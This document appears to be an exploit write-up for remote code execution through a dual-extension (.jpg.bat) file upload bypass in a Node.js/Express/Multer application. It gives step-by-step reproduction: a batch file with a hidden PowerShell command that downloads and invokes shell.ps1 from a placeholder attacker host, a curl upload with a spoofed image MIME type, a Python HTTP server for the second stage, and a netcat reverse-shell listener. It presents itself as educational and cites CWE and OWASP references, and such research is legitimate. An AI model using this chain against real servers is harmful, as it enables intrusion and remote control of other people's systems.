# Remote Code Execution via Dual Extension File Upload Bypass in Node.js Web Application

**Affected Application:** Node.js Web Application NA
**Severity:** Critical
**Author:** @AdminGhost
**License:** Educational Use Only

**Platforms:** Web, Windows
**Vulnerability Types:** Unrestricted Upload of File with Dangerous Type, Improper Input Validation, Security Misconfiguration
**Attack Vector:** Server-Side File Upload Bypass (Network, No Authentication Required)
**Outcomes:** Remote Code Execution

---

## Executive Summary
This exploit demonstrates how an attacker can upload a file with a double extension (e.g., .jpg.bat) to bypass frontend and backend file checks, resulting in arbitrary command execution and a reverse shell.

## Technical Description
Root cause: lack of strict file extension enforcement combined with reliance on client-supplied MIME type validation. Dual extensions have long been used to bypass upload filters, and this remains common in improperly configured upload features across many backend stacks — not limited to PHP, as this case demonstrates against a Node.js/Express + Multer implementation. Attack chain: the attacker uploads reverse.jpg.bat via a spoofed MIME type (image/jpeg) to the exposed /upload endpoint; privilege escalation is not required since the payload executes as the web server user; a reverse shell gained this way enables further post-exploitation payloads as a persistence mechanism; evasion relies on filename obfuscation (the dual extension) and content-type spoofing. This is a common tactic for initial access by threat actors (MITRE ATT&CK T1190 — Exploit Public-Facing Application), with observed evolution from classic PHP web shells toward more evasive payload formats across different backend languages and runtimes. Honeypot data shows frequent attempts to upload files such as .jpg.php and .png.bat, indicating this is an actively probed-for pattern rather than a purely theoretical one. Business impact centers on a remote attacker gaining command execution on production systems, with PCI-DSS, HIPAA, and GDPR implications if resulting access leads to a data breach.

## Prerequisites
- An upload feature exists and the backend accepts files based on client-supplied MIME type without deep extension/content validation
- Uploaded files are executed on the server (no restriction on script execution in the upload path)
- Attacker access to the upload form/endpoint plus basic tooling (curl or Burp Suite for the spoofed upload, netcat for the listener, a simple HTTP server to host the second-stage script)

## Test Environment
```
A local Node.js server (Windows host) with a React frontend, using Express and Multer for the upload endpoint. Tools: Node.js, Express, Multer, Netcat, and a Python HTTP server for hosting the second-stage PowerShell script. Testing performed in an isolated VM.
```

## Environment Setup
Create reverse.bat containing `@echo off` followed by a hidden PowerShell command that downloads and invokes shell.ps1 from the attacker's HTTP server: `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://<attacker-ip>:8000/shell.ps1')"`. Rename the file to reverse.jpg.bat. Host shell.ps1 on the attacker machine with `python -m http.server 8000`, and start a listener with `nc -lvnp 4444`.

## Step-by-Step Reproduction

### Step 01: Craft the dual-extension payload
**Action:**
Create reverse.bat with the hidden PowerShell download-and-invoke command targeting shell.ps1, then rename the file to reverse.jpg.bat.

**Expected Outcome:**
The file appears as an image upload (double extension masking) while Windows still treats the final .bat extension as executable.

### Step 02: Upload with a spoofed MIME type and host the second-stage script
**Action:**
Upload the file with `curl -X POST http://localhost:5000/upload -F "file=@reverse.jpg.bat;type=image/jpeg"`, serve shell.ps1 from the attacker machine with `python -m http.server 8000`, and start the listener with `nc -lvnp 4444`.

**Expected Outcome:**
The backend accepts the upload despite the .bat extension because the spoofed MIME type passes validation, and executes the file directly after upload.

### Step 03: Confirm the reverse shell callback
**Action:**
Wait for the executed .bat script to launch the hidden PowerShell process, download shell.ps1, and invoke it, triggering a connection back to the netcat listener.

**Expected Outcome:**
The nc listener (`nc -lvnp 4444`) receives an interactive reverse shell connection from the Node.js server host.

## Success Indicator
The nc listener receives a reverse shell connection from the target; server log output confirms the uploaded file was executed; a shell prompt appears in the listener, confirming command execution with the privileges of the web server process.

## Known Failure Modes
PowerShell execution is blocked by antivirus or endpoint protection. Incorrect MIME type spoofing causes the upload to be rejected. The file is uploaded and stored but never executed because the backend has no auto-execution logic for that path. The .bat extension is not the final extension in the filename (e.g. shell.jpg.bat.txt), so Windows does not treat the file as executable — confirmed in the source document's own edge-case testing, where this combination correctly failed to execute.

## References & Citations
- **[DOCS]** CWE-434: Unrestricted Upload of File with Dangerous Type (https://cwe.mitre.org/data/definitions/434.html)
- **[DOCS]** OWASP — Unrestricted File Upload (https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- **[DOCS]** MITRE ATT&CK T1190 — Exploit Public-Facing Application (https://attack.mitre.org/techniques/T1190/)

